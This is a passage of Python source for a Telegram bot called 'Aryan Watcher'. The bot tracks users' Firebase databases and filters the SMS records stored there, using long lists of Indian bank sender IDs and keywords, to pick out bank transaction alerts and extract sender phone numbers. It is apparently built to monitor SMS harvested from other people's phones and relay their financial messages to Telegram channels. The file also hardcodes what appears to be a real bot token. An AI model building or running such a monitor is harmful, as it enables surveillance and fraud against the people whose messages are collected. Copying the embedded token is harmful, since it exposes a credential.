"""
╔══════════════════════════════════════════════╗
║   ARYAN WATCHER  v4.4 (FINAL · FULL)         ║
║   SSE · Bank Filter · Sender Info · Debug    ║
║   Developed by @Aryan_babu99 (Aryan Babu)    ║
╚══════════════════════════════════════════════╝
pip install aiogram==3.17.0 aiohttp>=3.10.0 uvloop orjson
python bot.py
"""

import asyncio, json, os, time, logging, re, html, glob, hashlib
from datetime import datetime
from copy import deepcopy

import aiohttp
from aiohttp import web
from aiogram import Bot, Dispatcher, F, Router
from aiogram.types import (
    Message, CallbackQuery, ReplyKeyboardMarkup, KeyboardButton,
    InlineKeyboardMarkup, InlineKeyboardButton, FSInputFile,
)
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage

try:
    import orjson as _json
    _ORJSON = True
except ImportError:
    _json = json
    _ORJSON = False

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("AryanWatcher")

# ══════════════════════════════════════════════
#  CONFIG
# ══════════════════════════════════════════════
BOT_TOKEN      = os.getenv("BOT_TOKEN", "8955004390:AAFrQcAJmfF1IDIc6YrAhtrhJCKVH5NSabs")
OWNER_ID       = 7949539794
ADMIN_ID       = 8897775081
OWNER_USERNAME = "@Aryan_babu99"
OWNER_NAME     = "Aryan Babu"
DEVELOPED_BY   = "@Aryan_babu99"
BOT_NAME       = "Aryan Watcher"
FB_LOG_CH      = -1004379319158
FORCE_CH_ID    = -1003223668976
FORCE_CH_LINK  = "https://t.me/CIPHER889988"
DATA_FILE      = "bot_data.json"

ADMINS = {OWNER_ID, ADMIN_ID}

# ══════════════════════════════════════════════
#  CUSTOM EMOJI IDs
# ══════════════════════════════════════════════
E_FIRE        = "6235628846855492222"
E_HEART       = "6147617184479711380"
E_HACKER      = "6235572922086331108"
E_BLACK_FLAME = "6235582469798630291"
E_HAND        = "6235717714023814969"
E_CALENDAR    = "6238042150324409739"
E_GREEN_CHECK = "6111493206690499107"
E_RED_BADGE   = "6147565374289220368"
E_MONEY       = "6235628846855492222"
E_PHONE       = "6235572922086331108"
E_GLOBE       = "6235582469798630291"
E_BELL        = "6235717714023814969"
E_GEAR        = "6238042150324409739"
E_CLOCK       = "6111493206690499107"
E_CHART       = "6147565374289220368"
E_TV          = "6147617184479711380"
E_DIAMOND     = "6235628846855492222"
E_ROCKET      = "6235572922086331108"
E_BOLT        = "6235582469798630291"
E_CROSS       = "6235717714023814969"

def e(eid, fallback="🔥"):
    return f'<tg-emoji emoji-id="{eid}">{fallback}</tg-emoji>'

def collapse_footer():
    """Premium collapsible footer (only branding, no random quotes)."""
    return (
        "<blockquote expandable>"
        f"{e(E_DIAMOND, '💎')} <b>{BOT_NAME}</b>\n"
        f"👑 <b>{OWNER_NAME}</b> · <i>{DEVELOPED_BY}</i>\n"
        "━━━━━━━━━━━━━━━━━━━\n"
        f"{e(E_BOLT, '⚡')} <i>Streaming · Real-Time · Bank Filter</i>\n"
        f"{e(E_ROCKET, '🚀')} <i>Premium Monitoring Service</i>"
        "</blockquote>"
    )

# ══════════════════════════════════════════════
#  MEGA BANK SENDER WHITELIST (500+)
# ══════════════════════════════════════════════
BANK_SENDERS = {
    # PUBLIC SECTOR
    "SBIBNK", "SBIPSG", "SBIINB", "SBINNN", "SBINOT", "SBIOTP",
    "SBICRD", "SBIOLA", "MYSBIC", "SBICGV", "GOSBIC", "SBICHR",
    "SBIUPI", "SBISMS", "SBIALR", "SBITXN",
    "PNBSMS", "PNBBNK", "PNBOTP", "PNBUPI", "PNBTXN", "PNBALR",
    "BOBTXN", "BOBMSG", "BARBSM", "BOBOTP", "BOBTRE", "BOBCRD",
    "BOBFSL", "BOBSCF", "BOBCRM", "BOBBIZ", "BOBUPI", "BOBCMS",
    "BOBFRM", "BOBALR", "BOBSMS",
    "CANBNK", "CNRBNK", "CANOTP", "CANUPI", "CANTXN", "CANALR",
    "INDBNK", "INDBKS", "INDOTP", "INDUPI", "INDTXN", "INDALR",
    "UCOBNK", "UCOOTP", "UCOUPI", "UCOTXN", "UCOALR",
    "IABORB", "IOBSMS", "IOBOTP", "IOBUPI", "IOBTXN", "IOBALR",
    "ABORBI", "BOISML", "BOIINT", "BOINJG", "BOIVKG", "BOIJGB",
    "BOIOTP", "BOIUPI", "BOITXN", "BOIALR",
    "UNIONB", "UBISMS", "UNIONOTP", "UNIONUPI", "UNIONTXN", "UNIONALR",
    "CENTBK", "CENTOTP", "CENTUPI", "CENTTXN", "CENTALR", "CBOL", "CBI",
    "IDBIBK", "IDBI", "IDBIOTP", "IDBIUPI", "IDBITXN", "IDBIALR",
    "PSBSMS", "PSBBNK", "PSBOTP", "PSBUPI", "PSBTXN",
    "MAHB", "MAHBSMS", "MAHBOTP", "MAHBUPI", "MAHBTXN",
    # PRIVATE
    "HDFCBK", "HDFCBN", "HDFCOTP", "HDFCUPI", "HDFCTXN", "HDFCALR",
    "HDFCMF", "HDFCLI", "HDFCCR", "HDFCFS",
    "ICICIB", "ICICIBK", "ICICIT", "ICICIOTP", "ICICIUPI", "ICICITXN",
    "ICICIALR", "ICICICR", "ICICIMU", "ICICIPR",
    "AXISBK", "AXIS", "AXISOTP", "AXISUPI", "AXISTXN", "AXISALR",
    "AXISCR", "AXISMF",
    "KOTAKB", "KOTAKS", "KOTAKOTP", "KOTAKUPI", "KOTAKTXN", "KOTAKALR",
    "KOTAKCR", "KOTAKMF",
    "YESBNK", "YESBK", "YESOTP", "YESUPI", "YESTXN", "YESALR",
    "IDFCFB", "IDFCBK", "IDFCTS", "IDFSIT", "IDFCOTP", "IDFCUPI",
    "IDFCTXN", "IDFCALR", "IDFCMF",
    "FDRLBN", "FEDBK", "FEDOTP", "FEDUPI", "FEDTXN", "FEDALR",
    "INDUSB", "INDB", "INDUSOTP", "INDUSUPI", "INDUSALR",
    "JANABN", "JANAOTP", "JANAUPI", "JANATXN",
    "RBLBNK", "RBLOTP", "RBLUPI", "RBLTXN",
    "DLXB", "DHANLAXMI", "DLXBOTP",
    "KVBL", "KVBOTP", "KVBUPI", "KVBTXN",
    "SIBANK", "SIBSMS", "SIBOTP", "SIBUPI", "SIBTXN",
    "KTKBNK", "KARB", "KTKOTP", "KTKUPI", "KTKTXN",
    "CIUB", "CIUBOTP", "CIUBUPI", "CIUBTXN",
    "CSBK", "CSBOTP", "CSBUPI",
    "CSBBNK", "CSBALR",
    "NTBL", "NAINITAL",
    "DBSBNK", "DBSOTP", "DBSUPI",
    "BANDHN", "BANDHAN", "BANDOTP", "BANDUPI",
    "DCBANK", "DCBBNK", "DCBOTP", "DCBUPI", "DCBTXN",
    "CITIBK", "CITIOTP", "CITIUPI",
    "HSBCIN", "HSBCOTP", "HSBCUPI",
    "SCBANK", "SCBOTP", "SCBUPI",
    "DBOTP", "DBUPI",
    "BARCLY", "BARCLAYS",
    # SMALL FINANCE
    "AUBANK", "AUBL", "AUOTP", "AUUPI", "AUTXN",
    "UJJIVAN", "UJJIVN", "UJJOTP", "UJJUPI",
    "EQUITAS", "EQOTP", "EQUPI",
    "SURYODAY", "SSFBNK", "SRYLTD", "SURYAOTP", "SURYAUPI",
    "UTKARSH", "UTKOTP", "UTKUPI",
    "ESAF", "ESAFOTP", "ESAFUPI",
    "CAPITAL", "CAPSFB", "CAPOTP", "CAPUPI",
    "FINCARE", "FINCAR", "FINOTP",
    "FSFB", "FSFBANK",
    # PAYMENT BANKS
    "PAYTM", "PAYTMB", "PAYTMOTP", "PAYTMUPI",
    "AIRBNK", "AIRPOTP", "AIRUPI",
    "JIOBKS", "JIOOTP", "JIOUPI",
    "IPPBNK", "IPPBOTP", "IPPBUPI",
    "NSDLPB", "NSDLOTP",
    "FINOPB", "FINO", "FINOOTP",
    "ADITYAPB", "APBOTP",
    # WALLETS / FINTECH
    "ONECRD", "SLICEP", "LAZPAY", "JUPBNK", "CREDCP", "JUSBNK",
    "BHIMAP", "BHIM", "BHIMOTP",
    "PHONEPE", "PHONEP", "PPEOTP",
    "GPAY", "GOOGLEPAY", "GPAYOTP",
    "AMZPAY", "AMAZONPAY", "AMZOTP",
    "MOBIKWIK", "MOBIK", "MOBIOTP",
    "FREECHARGE", "FREECH", "FCOTP",
    "RAZORPAY", "RAZOR", "RZPOTP",
    "PAYU", "PAYUOTP",
    "CCAVENUE", "CCAOTP",
    "BILLDESK", "BILLOTP",
    "CASHFREE", "CSHFRE", "CFOTP",
    "OLAMONEY", "OLAOTP",
    "UBERPAY", "UBEROTP",
    "SIMPLE", "SIMPLEOTP",
    "CRED", "CREDOTP",
    "POPCLUB", "POPOTP",
    "DREAMPLUG", "DREAMOTP",
    "MONEYVIEW", "MONEYOTP",
    # NBFCs
    "BAJAJF", "BAJAJ", "BAJOTP", "BAJFIN",
    "CHOFIN", "CHOLA", "CHOLOTP",
    "MUTHUT", "MUTFIN", "MUTHOTP", "MUTMOTP",
    "MCSLTD", "MCSOTP",
    "HDBFSL", "HDBOTP",
    "SATINC", "SATIN", "SATOTP",
    "CREDLA", "CREDILA", "CREDOTP",
    "MHOFIN", "MANAPPURAM", "MANOTP",
    "HEROFI", "HEROFC", "HEROOTP",
    "MMTRIP", "MMTOTP",
    "ABCINV", "ABCMONEY", "ABCOTP",
    "KOTAKS", "KOTSEC", "KSOTP",
    "BAJAJFS", "BAJFS", "BAJALR",
    "TATACAP", "TATCAP", "TATOTP",
    "SHRIRAM", "SHRIFIN", "SHRMOTP",
    "LNTFIN", "LNTF", "LNTOTP",
    "PNBHFL", "PNBH", "PNBHOTP",
    "LICHFL", "LICHF", "LICOTP",
    "HDFCHFL", "HDFCH", "HDFOTP",
    "ICICIHFL", "ICICIH", "ICIHOTP",
    "SBINBFC", "SBIHFC", "SBFOTP",
    "PIRAMAL", "PIRM", "PIRMOTP",
    "ADITYA", "ABCL", "ABCLOTP",
    "TATA", "TATAC", "TATOTP",
    "MAHINDRA", "MAHIND", "MAHOTP",
    "TRACTOR", "TMF", "TMFOTP",
    "UGRO", "UGROOTP",
    "CAPRIF", "CAPRI", "CAPROTP",
    "INCRED", "INCREDOTP",
    "LENDINGK", "LENDOTP",
    "OFBUSINESS", "OFB", "OFBOTP",
    "INDIASHL", "ISHL", "ISHLOTP",
    "RELIANCE", "RCL", "RCLOTP",
    "BAJAJHFL", "BAJHL", "BHLOTP",
    "INDOSTAR", "INDOST", "INDOTP",
    "PIRAMALH", "PIRHFL", "PIRHOTP",
    "ADANIF", "ADNFOTP",
    "JIOFIN", "JIOF", "JIOFOTP",
    # INSURANCE
    "LICIND", "LIC", "LICOTP", "LICPRM",
    "UIICHO", "UIIC", "UIICOTP",
    "HDFCLI", "HDFCL", "HLIOTP",
    "ICICIPR", "ICICIP", "IPRUOTP",
    "SBILIFE", "SBIL", "SBLOTP",
    "MAXLIFE", "MAXL", "MAXLOTP",
    "BAJAJAL", "BAJAJALL", "BALOTP",
    "TATAAIA", "TATAAI", "TAAOTP",
    "KOTAKLF", "KOTL", "KLFOTP",
    "BIRLA", "BIRLASL", "BSLOTP",
    "ADITYAB", "ABSLI", "ABSLOTP",
    "MHDIGI", "MAGMA", "MAGOTP",
    "MAXBUP", "NIVAB", "NIVOTP",
    "STARHL", "STARH", "STAROTP",
    "NIVA", "NIVABUPA", "NIVBOTP",
    "RELIANCEG", "RGL", "RGLOTP",
    "AVIVA", "AVIVAOTP",
    "DHFL", "DHFLOTP",
    # MUTUAL FUNDS
    "HDFCMF", "HDFCMFOTP",
    "NAVIMF", "NAVI", "NAVOTP",
    "DSPAMC", "DSP", "DSPOTP",
    "ICICIMF", "ICICIM", "IMFOTP",
    "SBIMF", "SBIM",
    "AXISMF", "AXISM", "AMFOTP",
    "KOTAKMF", "KOTM", "KMFOTP",
    "NIPPON", "NIPP", "NIPOTP",
    "FRANKLIN", "FRANK", "FRKOTP",
    "UTIMF", "UTI", "UTIOTP",
    "TATAMF", "TATAM", "TMFOTP",
    "ADITYABSL", "ABSL", "ABSLMF",
    "MIRAE", "MIRAEOTP",
    "MOTILAL", "MOSL", "MOSLOTP",
    "EDELWEISS", "EDEL", "EDELOTP",
    "PPFAS", "PPFASOTP",
    "ZERODHA", "ZEROD", "ZEROTP",
    "GROWW", "GROWWOTP",
    "UPSTOX", "UPSTX", "UPXOTP",
    "ANGEL", "ANGELOTP",
    "5PAISA", "5PAISAOTP",
    "IIFL", "IIFLOTP",
    # CREDIT CARDS
    "SBICRD", "SBICGV", "SBICHR", "SBICARD",
    "HDFCCR", "HDFCCRD",
    "ICICICR", "ICICICRD",
    "AXISCR", "AXISCRD",
    "KOTAKCR", "KOTAKCRD",
    "YESCR", "YESCRD",
    "IDFCCR", "IDFCCRD",
    "AMEX", "AMEXOTP",
    "CITICR", "SCBCR", "RBLCR", "FEDCR",
    "BOBCRD", "BOBFSL",
    # CO-OPERATIVE BANKS
    "SRCB", "BCBM", "TJSB", "TJSBNK", "TJSBIB", "TJSBPM", "TJSBSB",
    "COSMOS", "COSMOSB", "NKGSBK", "MSBLPN", "SDCCBK", "BCUBHO",
    "BMBL", "KDIX", "SVCX", "SVSX", "SULX", "SUNB", "SUMX",
    "SUTB", "SSLX", "UNSX", "BNBX", "BNCX", "BNSX",
    "BSBX", "BKCX", "BJUX", "BKXS", "BKDN", "BKID",
    "ABHY", "AMDN", "AJHC", "ALMORA", "AUCB",
    "BARB", "BGBX", "BMSX",
    "DCB", "DCBBNK", "DCBANK",
    "JANABN", "JANA", "JANOTP",
    "KARB", "KTKBNK", "KVB", "KVBL",
    "NKB", "NKGSB", "NKBOTP",
    "PATS", "PATAN", "PATANB",
    "RSCB", "RSCBOTP",
    "SIBL", "SIBANK", "SIBOTP",
    "SMCBLT", "SMCBL", "SMCBOTP",
    "SDCCBK", "SINDHUDURG", "SDCCOTP",
    "TJSB", "TJSBNK", "TJSBOTP",
    "VARA", "VARACHHA", "VARAOTP",
    "VASB", "VASAI", "VASAOTP",
    "VSB", "VIJAYA", "VSBOTP",
    "YAVATMAL", "YAV", "YAVOTP",
    "ZILA", "ZILAOTP",
    "ABHYUDAYA", "ABHY", "ABHYOTP",
    "AHMEDNAGAR", "AMDN", "AMDNB",
    "AKOLA", "AKOLAOTP",
    "AMRAVATI", "AMR", "AMROTP",
    "ANDHRA", "ANDHRAB", "ANDBOTP",
    "APNA", "APNAB", "APNAOTP",
    "BARODA", "BARB", "BARBOTP",
    "BHAGINI", "BNSX", "BNSOTP",
    "BHANDARI", "BHAND", "BHANDOTP",
    "BHARAT", "BCBM", "BCBMOTP",
    "BIJNOR", "BJUX", "BJUXOTP",
    "BETUL", "BNBX", "BNBXOTP",
    "CHITNAVISPURA", "CHIT", "CHITOTP",
    "CITIZEN", "CITIZ", "CITZOTP",
    "DEOGIRI", "DEOG", "DEOGOTP",
    "DOMBIVLI", "DOMB", "DOMBOTP",
    "GANESH", "GANESHOTP",
    "GOKAK", "GOKAKOTP",
    "HIMACHAL", "HPSCB", "HPSOTP",
    "IDUKKI", "IDUK", "IDUKOTP",
    "INDORE", "INDOREOTP",
    "JALGAON", "JALG", "JALGOTP",
    "JAMMU", "JKBANK", "JKOTP",
    "JANATA", "JANATAOTP",
    "KALYAN", "KALY", "KALYOTP",
    "KANARA", "KANARAOTP",
    "KARAD", "KARADOTP",
    "KARNATAKA", "KARB", "KARBOTP",
    "KERALA", "KERALAOTP",
    "KOLHAPUR", "KOLH", "KOLHOTP",
    "KOTA", "KOTAOTP",
    "LATUR", "LATUROTP",
    "MADHAV", "MADH", "MADHOTP",
    "MAHESH", "MSBLPN", "MSBLOTP",
    "MALKAPUR", "MALK", "MALKOTP",
    "MANDVI", "MANDV", "MANDOTP",
    "MANJRA", "MANJ", "MANJOTP",
    "MEHSANA", "MEHS", "MEHSOTP",
    "MOTIRAM", "MOTI", "MOTIOTP",
    "NAGARIK", "NAGAR", "NAGOTP",
    "NAGPUR", "NAGP", "NAGPOTP",
    "NANDED", "NAND", "NANDOTP",
    "NASHIK", "NASH", "NASHOTP",
    "NILKANTH", "NILK", "NILKOTP",
    "NIRMAL", "NIRM", "NIRMOTP",
    "NUTAN", "NUTANOTP",
    "PANDHARPUR", "PAND", "PANDOTP",
    "PARBHANI", "PARB", "PARBOTP",
    "PIMPRI", "PIMP", "PIMPOTP",
    "PUNE", "PUNEOTP",
    "RAJKOT", "RAJK", "RAJKOTP",
    "RATNAGIRI", "RATN", "RATNOTP",
    "SANGAMNER", "SANG", "SANGOTP",
    "SANGLI", "SANGL", "SANGLOTP",
    "SATARA", "SATARAOTP",
    "SHIVAJI", "SHIV", "SHIVOTP",
    "SHREE", "SHREEOTP",
    "SOLAPUR", "SOLA", "SOLAOTP",
    "SURAT", "SURATOTP",
    "THANE", "THANEOTP",
    "TIRUPATI", "TIRU", "TIRUOTP",
    "UDGIR", "UDGIOTP",
    "UNA", "UNAOTP",
    "VARDHMAN", "VARDH", "VARDOTP",
    "VIJAY", "VIJAYOTP",
    "VISHWAS", "VISH", "VISHOTP",
    "WARDHA", "WARDHAOTP",
    # RRBs
    "BGBX", "BGBOTP", "BGBUPI",
    "BARODAUP", "BARUPOTP",
    "KGB", "KGBOTP", "KGBUPI",
    "JRGB", "JRGBOTP",
    "MPGB", "MPGBOTP",
    "APGB", "APGBOTP",
    "TSGB", "TSGBOTP",
    "JHGB", "JHGBOTP",
    "UKGB", "UKGBOTP",
    "HPGB", "HPGBOTP",
    "PBGB", "PBGBOTP",
    "HGB", "HGBOTP",
    "UPGB", "UPGBOTP",
    "BRGB", "BRGBOTP",
    "WBGB", "WBGBOTP",
    "ORGB", "ORGBOTP",
    "ASGB", "ASGBOTP",
    "MEGB", "MEGBOTP",
    "NAGB", "NAGBOTP",
    "MIZGB", "MIZGBOTP",
    "TRGB", "TRGBOTP",
    "SKGB", "SKGBOTP",
    "JKGB", "JKGBOTP",
    "CGGB", "CGGBOTP",
    "GGB", "GGBOTP",
    "JGB", "JGBOTP",
    "SGB", "SGBOTP",
    "VGB", "VGBOTP",
    "DGB", "DGBOTP",
    # OTHER FINANCIAL
    "NPCI", "NPCIOTP", "NPCIUPI",
    "UPI", "UPIOTP", "UPITXN",
    "IMPS", "IMPSOTP", "IMPSTXN",
    "NEFT", "NEFTOTP", "NEFTTXN",
    "RTGS", "RTGSOTP", "RTGSTXN",
    "BHARATQR", "BHARATBILL",
    "AEPS", "AEPSOTP",
    "RUPAY", "RUPAYOTP",
    "VISA", "VISAOTP",
    "MASTERCARD", "MASTERCARDOTP",
    "MAESTRO", "MAESTROOTP",
    "NFS", "NFSOTP",
    "EPFO", "EPFOOTP",
    "PPF", "PPFOTP",
    "NPS", "NPSOTP",
    "GSTN", "GSTNOTP",
    "TRACES", "TRACESOTP",
    "CDSL", "CDSLOTP",
    "CAMS", "CAMSOTP",
    "KARVY", "KARVYOTP",
    "KFINTECH", "KFINOTP",
    "LINKDIN", "LINKDINOTP",
}

# ══════════════════════════════════════════════
#  MEGA BANK KEYWORDS (list-based — 300+)
# ══════════════════════════════════════════════
BANK_KEYWORDS = [
    # DEBIT / CREDIT
    "debited", "debit", "credited", "credit", "deducted", "deduction",
    "withdrawn", "withdraw", "withdrawal", "deposited", "deposit",
    "charged", "charge", "charges", "fee", "fees", "penalty",
    "spent", "spend", "expense", "expenditure", "paid", "pay", "payment",
    "received", "receive", "transferred", "transfer", "send", "sent",
    "refund", "reversal", "reversed", "reverted",
    "purchase", "bought", "shopping",
    # ACCOUNT / BALANCE
    "a/c", "acct", "account", "account no", "acc no",
    "balance", "bal", "avail bal", "available bal",
    "available balance", "closing balance", "opening balance",
    "ledger balance", "current balance",
    "balance is", "bal is", "bal rs", "bal. rs",
    # TRANSACTION
    "txn", "transaction", "trans", "transact",
    "txn id", "txn no", "transaction id", "transaction no",
    "ref no", "reference no", "ref. no",
    "utr", "utr no", "rrn",
    # PAYMENT METHODS
    "upi", "imps", "neft", "rtgs",
    "upi id", "upi ref", "upi txn",
    "imps ref", "neft ref", "rtgs ref",
    "wallet", "wallet txn",
    # CARD
    "card", "debit card", "credit card", "atm card",
    "card no", "card ending", "card xx",
    "atm", "atm txn", "atm withdrawal",
    "pos", "pos txn", "pos purchase",
    "ecom", "e-commerce", "online txn",
    # BANK NAMES
    "sbi", "state bank", "hdfc", "icici", "axis", "kotak",
    "pnb", "punjab national", "bob", "bank of baroda",
    "canara", "indian bank", "uco", "iob", "indian overseas",
    "yes bank", "idfc", "federal", "indusind",
    "jana", "paytm", "airtel", "jio",
    "au bank", "ujjivan", "equitas", "suryoday", "utkarsh", "esaf",
    # NOTIFICATION
    "alert", "notification", "info", "information", "update",
    "confirm", "confirmation", "successful", "success",
    "approved", "approval", "declined", "failed",
    "processed", "completed", "complete",
    "pending", "rejected",
    # AMOUNT / CURRENCY
    "rs", "inr", "₹", "amount", "amt",
    # UPI / APP
    "gpay", "google pay", "phonepe", "bhim",
    "amazon pay", "mobikwik", "freecharge",
    "razorpay", "payu", "ccavenue", "billdesk",
    # SPECIFIC
    "emi", "loan", "interest",
    "salary", "pension",
    "dividend", "cheque", "chq", "draft", "dd",
    "fd", "fixed deposit", "rd", "recurring deposit",
    # MISC
    "reward", "points", "cashback",
    "bill", "bill pay", "bill payment",
    "recharge", "recharged",
    "prepaid", "postpaid",
    "insurance", "premium",
    "tax", "gst", "tds",
    "toll", "fastag",
    "metro", "bus", "cab", "fuel",
    "electricity", "water", "gas", "broadband",
    # HINDI
    "जमा", "निकासी", "खाता", "शेष", "राशि",
    "लेनदेन", "भुगतान", "प्राप्त", "व्यय",
    "बैलेंस", "क्रेडिट", "डेबिट",
    # VERBS
    "has been", "have been",
    "successfully", "failed to",
    "from a/c", "to a/c", "from ac", "to ac",
    "from account", "to account",
    "debited from", "credited to",
    "transferred to", "transferred from",
    "paid to", "paid from", "received from",
    "sent to", "sent from",
    "charged to", "charged from",
    # REF / ID
    "ref", "reference", "ref id",
    "txn ref", "transaction ref",
    "order id", "order no",
    "invoice", "invoice no",
    "receipt", "receipt no",
    # STATUS
    "status", "updated",
    "has been credited", "has been debited",
    "has been processed", "has been approved",
    "has been declined", "has been failed",
    "successfully credited", "successfully debited",
    "successfully processed", "successfully paid",
    "successfully transferred", "successfully received",
    # ACCOUNT SPECIFIC
    "account number",
    "a/c no", "a/c number",
    "ending with", "ending in",
    # UPI SPECIFIC
    "upi transaction", "upi ref no", "upi ref id",
    "vpa", "@upi", "@ybl", "@paytm",
    "@okaxis", "@oksbi", "@okhdfcbank", "@okicici",
    # NEFT / IMPS / RTGS
    "neft txn", "neft ref", "neft transaction",
    "imps txn", "imps ref", "imps transaction",
    "rtgs txn", "rtgs ref", "rtgs transaction",
    # ATM / POS
    "atm cash", "pos payment", "ecom purchase",
    "online purchase",
    # EMI / LOAN
    "emi debit", "emi credit", "emi payment",
    "loan emi", "loan payment",
    "loan disbursal", "loan disbursed",
    "loan approved", "loan rejected",
    # BILL / PAYMENT
    "bill paid", "bill generated", "bill amount",
    "prepaid recharge", "postpaid bill",
    # FD / RD
    "fd created", "fd maturity",
    "rd installment",
    # CHEQUE / DRAFT
    "chq no", "dd no", "cleared", "clearing",
    # INTEREST / DIVIDEND
    "interest credit", "interest paid", "interest earned",
    "dividend credit",
    # SALARY / PENSION
    "salary credit", "salary credited",
    "pension credit", "pension credited",
    # TAX / GST
    "tax payment", "gst payment", "tds deducted",
    # TOLL / FASTAG
    "toll payment", "toll txn",
    "fastag recharge", "fastag txn",
    # INSURANCE
    "insurance premium", "insurance payment",
    "premium paid", "premium debited",
    # REWARD / POINTS
    "reward points", "reward credited",
    "points credited", "points redeemed",
    "cashback credited", "cashback received",
    # INDIAN SPECIFIC
    "rupay", "visa", "mastercard", "maestro",
    "npci", "nfs", "aeps",
    "bharat billpay", "bharat qr",
    "clr bal", "total bal",
]

def _is_word_chars(s):
    return all(c.isalnum() or c == '_' for c in s)

_parts = []
for _k in BANK_KEYWORDS:
    _esc = re.escape(_k)
    if _is_word_chars(_k):
        _parts.append(rf'\b{_esc}\b')
    else:
        _parts.append(_esc)
BANK_KW = re.compile(r'(?:' + '|'.join(_parts) + r')', re.I)

# ══════════════════════════════════════════════
#  OTP / PROMO / SCAM REJECT
# ══════════════════════════════════════════════
REJECT_KW = re.compile(
    r"(?:otp|one.?time|verification code|promo|cashback offer|offer|discount|"
    r"login|new login|shipped|delivered|order|bill due|statement|"
    r"congratulations|prize|free|win|claim|"
    r"challan|e.?challan|vehicle|rto|morTH|paynow|traffic|violation|"
    r"red light|jumping|fined|parivahan|vaahan|"
    r"check status|nxt.?gen|nxtpio|pages\.dev|bit\.ly|tinyurl|"
    r"traffic police|police|gj\d{2}|gj\d{2}[a-z]{2}\d{4})",
    re.I,
)

def extract_sender_id(frm: str) -> str:
    f = (frm or "").upper().strip()
    if "-" in f:
        parts = f.split("-")
        if len(parts[-1]) == 1 and parts[-1] in ("S", "T", "P", "G"):
            parts = parts[:-1]
        f = parts[-1] if parts else f
    return f.strip()

def extract_sender_full(md: dict, body: str):
    """Extract sender_id (bank code) and sender_number (phone) from message."""
    raw_values = []
    fields = [
        "originatingAddress", "originating_address",
        "senderId", "sender_id",
        "senderAddress", "sender_address",
        "sender", "from", "address",
        "source", "origin", "phoneNumber", "phone_number",
        "msisdn", "number",
    ]
    for f in fields:
        v = md.get(f)
        if v is None or v == "":
            continue
        if isinstance(v, dict):
            for inner in ("number", "address", "id", "phone", "phoneNumber", "value", "name"):
                iv = v.get(inner)
                if iv:
                    raw_values.append(str(iv).strip())
                    break
        elif isinstance(v, list):
            continue
        else:
            raw_values.append(str(v).strip())

    sender_id = ""
    sender_number = ""
    for raw in raw_values:
        if not raw:
            continue
        raw_clean = raw.strip()
        digits = re.sub(r'\D', '', raw_clean)
        if len(digits) >= 10:
            if not sender_number:
                sender_number = raw_clean
            continue
        if raw_clean.isdigit() and len(raw_clean) <= 4:
            continue
        if not sender_id:
            if "-" in raw_clean:
                parts = raw_clean.upper().split("-")
                for p in parts:
                    p = p.strip()
                    if 3 <= len(p) <= 10 and not p.isdigit():
                        sender_id = p
                        break
                if not sender_id:
                    sender_id = raw_clean.upper()
            else:
                sender_id = raw_clean.upper()

    # Fallback: body suffix (e.g. "-CBol" → CBOL)
    if not sender_id:
        body_stripped = body.strip()
        m = re.search(r'[-–]\s*([A-Za-z][A-Za-z0-9]{2,10})\s*\.?\s*$', body_stripped)
        if m:
            candidate = m.group(1).upper()
            common_words = {"THE", "AND", "FOR", "YOU", "ARE", "NOT", "YOUR", "WITH", "THIS", "FROM"}
            if candidate not in common_words:
                sender_id = candidate

    return sender_id or "—", sender_number or "—"

def is_bank_sms(sender_id: str, sender_number: str, body: str):
    """3-layer filter: scam reject → sender whitelist → body keywords."""
    if not body:
        return False, "empty body"
    body_l = body.lower()
    m = REJECT_KW.search(body_l)
    if m:
        return False, f"reject: {m.group(0)}"
    if sender_id and sender_id != "—":
        clean_sid = sender_id.upper().strip()
        if "-" in clean_sid:
            parts = clean_sid.split("-")
            if len(parts[-1]) == 1 and parts[-1] in ("S", "T", "P", "G"):
                parts = parts[:-1]
            clean_sid = parts[-1].strip()
        if clean_sid in BANK_SENDERS:
            return True, f"sender_id: {clean_sid}"
    if sender_number and sender_number != "—":
        s = extract_sender_id(sender_number)
        if s in BANK_SENDERS:
            return True, f"sender_number: {s}"
    m = BANK_KW.search(body)
    if m:
        return True, f"body: {m.group(0)}"
    return False, "no match"

# ══════════════════════════════════════════════
#  STORAGE
# ══════════════════════════════════════════════
_DEF = {
    "bot_on": True,
    "users": {},
    "fb_log_seen": [],
    "banned": [],
    "admins": [OWNER_ID, ADMIN_ID],
}

def load():
    if os.path.exists(DATA_FILE):
        try:
            with open(DATA_FILE) as f:
                d = json.load(f)
        except Exception as ex:
            log.error(f"load err: {ex}")
            return deepcopy(_DEF)
        for k, v in _DEF.items():
            d.setdefault(k, deepcopy(v))
        for a in (OWNER_ID, ADMIN_ID):
            if a not in d["admins"]:
                d["admins"].append(a)
        return d
    return deepcopy(_DEF)

_saving = False
_pending_save = False
_save_lock = asyncio.Lock()

def save(d):
    global _saving, _pending_save
    if _saving:
        _pending_save = True
        return
    _saving = True
    asyncio.create_task(_do_save(d))

async def _do_save(d):
    global _saving, _pending_save
    await asyncio.sleep(0.4)
    async with _save_lock:
        try:
            with open(DATA_FILE, "w") as f:
                json.dump(d, f, indent=2)
        except Exception as ex:
            log.error(f"save err: {ex}")
        _saving = False
        if _pending_save:
            _pending_save = False
            save(d)

def usr(uid, d):
    k = str(uid)
    if k not in d["users"]:
        d["users"][k] = {
            "firebases": [], "channels": [],
            "seen_msgs": {}, "username": "",
            "debug": False,
            "stats": {"sent": 0, "rejected": 0, "today": 0, "date": ""},
        }
    u = d["users"][k]
    u.setdefault("firebases", [])
    u.setdefault("channels", [])
    u.setdefault("seen_msgs", {})
    u.setdefault("username", "")
    u.setdefault("debug", False)
    u.setdefault("stats", {"sent": 0, "rejected": 0, "today": 0, "date": ""})
    return u

def is_admin(uid, d):
    return uid in ADMINS or uid in d.get("admins", [])

# ══════════════════════════════════════════════
#  SESSION + ERROR REPORT
# ══════════════════════════════════════════════
_session = None
_error_rate = {}

def get_session():
    global _session
    if _session is None or _session.closed:
        _session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=0, ttl_dns_cache=300)
        )
    return _session

async def report_error(bot, key, msg_text):
    now = time.time()
    if now - _error_rate.get(key, 0) < 300:
        return
    _error_rate[key] = now
    try:
        await bot.send_message(
            OWNER_ID,
            f"⚠️ <b>ERROR</b>\n"
            "━━━━━━━━━━━━━━━━━━━\n"
            f"🔑 <b>Key</b> : <code>{html.escape(key[:60])}</code>\n"
